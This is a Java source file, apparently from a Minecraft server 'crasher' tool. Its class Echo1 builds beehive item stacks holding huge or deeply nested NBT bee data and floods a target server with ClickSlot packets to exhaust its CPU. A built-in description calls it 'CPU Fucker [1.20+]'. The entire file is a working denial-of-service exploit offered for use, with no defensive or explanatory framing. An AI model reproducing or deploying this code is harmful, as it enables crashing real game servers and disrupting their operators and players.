package us.whitedev.crashers.impl;

import de.florianmichael.vialoadingbase.ViaLoadingBase;
import it.unimi.dsi.fastutil.ints.Int2ObjectArrayMap;
import it.unimi.dsi.fastutil.ints.Int2ObjectOpenHashMap;
import net.minecraft.item.ItemStack;
import net.minecraft.item.Items;
import net.minecraft.nbt.NbtCompound;
import net.minecraft.nbt.NbtList;
import net.minecraft.network.packet.c2s.play.ClickSlotC2SPacket;
import net.minecraft.screen.slot.SlotActionType;
import org.jetbrains.annotations.NotNull;
import us.whitedev.crashers.Crasher;
import us.whitedev.helpers.PacketHelper;
import us.whitedev.protocol.XynisProtocol;
import us.whitedev.protocol.components.data.DataComponents;
import us.whitedev.protocol.components.data.impl.DataBees;
import us.whitedev.protocol.components.objects.ItemType;
import us.whitedev.protocol.packets.PacketCodec;
import us.whitedev.protocol.packets.play.PacketContainerClick;
import us.whitedev.utils.OptionType;
import us.whitedev.utils.OptionUtil;

import java.util.ArrayList;
import java.util.List;
import java.util.Locale;

public class Echo1 implements Crasher {
    private static final String METHOD_NAME = "Echo1";
    private boolean enabled = false;

    @Override
    public void onMethod(String[] args) {
        int packets = Integer.parseInt(args[2]);
        int size = Integer.parseInt(args[3]);
        int depth = Integer.parseInt(args[4]);
        String type = args[5].toLowerCase(Locale.ROOT);

        setEnabled(true);
        msgHelper.sendMessage("Starting crashing with &f" + getName(), true);

        int protocol = ViaLoadingBase.getInstance().getTargetVersion().getVersion();
        if (XynisProtocol.SUPPORTED_PROTOCOLS.contains(protocol) && type.equals("main2")) {
            sendMain2DataPackets(size, protocol, packets);
        } else {
            ItemStack stack;
            switch (type) {
                case "netty1" -> stack = getNettyStack1(size);
                case "main1" -> stack = getMainStack1(size, depth);
                case "netty2" -> stack = getNettyStack2(size);
                default -> stack = getMainStack2(size);
            }
            for (int i = 0; i < packets; i++)
                PacketHelper.send(new ClickSlotC2SPacket(0, 0, 20, 0, SlotActionType.PICKUP_ALL, stack, new Int2ObjectOpenHashMap<>()));
        }
        setEnabled(false);
        msgHelper.sendMessage("Attack &asuccessful &7finished!", true);
    }

    private void sendMain2DataPackets(int size, int protocol, int packets) {
        List<DataBees.BeeEntry> list = new ArrayList<>();
        for (int i = 0; i < size; i++) list.add(new DataBees.BeeEntry(new NbtCompound(), 0, 0));
        DataComponents components = new DataComponents();
        components.put(new DataBees(list));
        us.whitedev.protocol.components.objects.ItemStack stack =
                new us.whitedev.protocol.components.objects.ItemStack(ItemType.BEEHIVE.getId(protocol), 1, components);
        PacketCodec.sendPacket(new PacketContainerClick(protocol, 0, 1, 10,
                PacketContainerClick.ContainerActionType.CLICK_ITEM, PacketContainerClick.ContainerAction.RIGHT_CLICK,
                stack, new Int2ObjectArrayMap<>()), packets);
    }

    private @NotNull ItemStack getMainStack2(int size) {
        NbtCompound blockEntityTag = new NbtCompound();
        NbtList beesList = new NbtList();
        for (int i = 0; i < size; i++) beesList.add(new NbtCompound());
        blockEntityTag.put("Bees", beesList);
        NbtCompound beeHiveTag = new NbtCompound();
        beeHiveTag.put("BlockEntityTag", blockEntityTag);
        ItemStack is = new ItemStack(Items.BEEHIVE);
        is.setNbt(beeHiveTag);
        return is;
    }

    private @NotNull ItemStack getNettyStack2(int size) {
        NbtCompound blockEntityTag = new NbtCompound();
        blockEntityTag.putString("id", "minecraft:beehive");
        NbtList beesList = new NbtList();
        for (int i = 0; i < size; ++i) {
            NbtCompound beeEntry = new NbtCompound();
            NbtCompound entityData = new NbtCompound();
            entityData.putString("id", "minecraft:bee");
            entityData.putFloat("Health", 10.0f);
            entityData.putByte("HasNectar", (byte) 1);
            beeEntry.put("EntityData", entityData);
            beeEntry.putInt("MinOccupationTicks", 1);
            beeEntry.putInt("TicksInHive", 1);
            beesList.add(beeEntry);
        }
        blockEntityTag.put("Bees", beesList);
        NbtCompound tag = new NbtCompound();
        tag.put("BlockEntityTag", blockEntityTag);
        ItemStack is = new ItemStack(Items.BEEHIVE);
        is.setNbt(tag);
        return is;
    }

    private @NotNull ItemStack getNettyStack1(int size) {
        NbtCompound compoundTag = new NbtCompound();
        NbtList beesList = new NbtList();
        for (int i = 0; i < size; ++i) {
            NbtCompound beeTag = new NbtCompound();
            NbtCompound entityData = new NbtCompound();
            entityData.putString("id", "minecraft:bee");
            entityData.putFloat("Health", 10.0f);
            entityData.putByte("HasNectar", (byte) 1);
            entityData.putByte("HasStung", (byte) 0);
            beeTag.put("EntityData", entityData);
            beeTag.putInt("MinOccupationTicks", 2400);
            beeTag.putInt("TicksInHive", 1000);
            beesList.add(beeTag);
        }
        compoundTag.put("Bees", beesList);
        compoundTag.putString("id", "minecraft:beehive");
        ItemStack is = new ItemStack(Items.BEEHIVE);
        is.setNbt(compoundTag);
        return is;
    }

    private @NotNull ItemStack getMainStack1(int size, int depth) {
        NbtCompound compoundTag = new NbtCompound();
        NbtList beesList = new NbtList();
        for (int i = 0; i < size; ++i) {
            NbtCompound entityData = new NbtCompound();
            NbtCompound current = entityData;
            for (int j = 0; j < depth; j++) {
                NbtCompound next = new NbtCompound();
                next.put("nested", new NbtCompound());
                current = next;
            }
            entityData.put("deeplyNested", current);
            entityData.putString("id", "minecraft:bee");
            entityData.putFloat("Health", 10.0f);
            NbtCompound beeTag = new NbtCompound();
            beeTag.put("EntityData", entityData);
            beesList.add(beeTag);
        }
        compoundTag.put("Bees", beesList);
        compoundTag.putString("id", "minecraft:beehive");
        ItemStack is = new ItemStack(Items.BEEHIVE);
        is.setNbt(compoundTag);
        return is;
    }

    @Override public String getName() { return METHOD_NAME; }
    @Override public boolean getEnabled() { return enabled; }
    @Override public void setEnabled(boolean bool) { this.enabled = bool; }
    @Override public String getArgsUsage() { return "Packets[1], Mode[Map], NBTPower[16000]"; }
    @Override public String getDescription() { return "CPU Fucker [1.20+]"; }
    @Override public List<OptionUtil> getOptions() {
        return List.of(
            new OptionUtil("Power", OptionType.INTEGER),
            new OptionUtil("Size", OptionType.INTEGER),
            new OptionUtil("Depth", OptionType.INTEGER),
            new OptionUtil("Type", OptionType.LIST, new String[]{"Netty1","Netty2","Main1","Main2"})
        );
    }
}
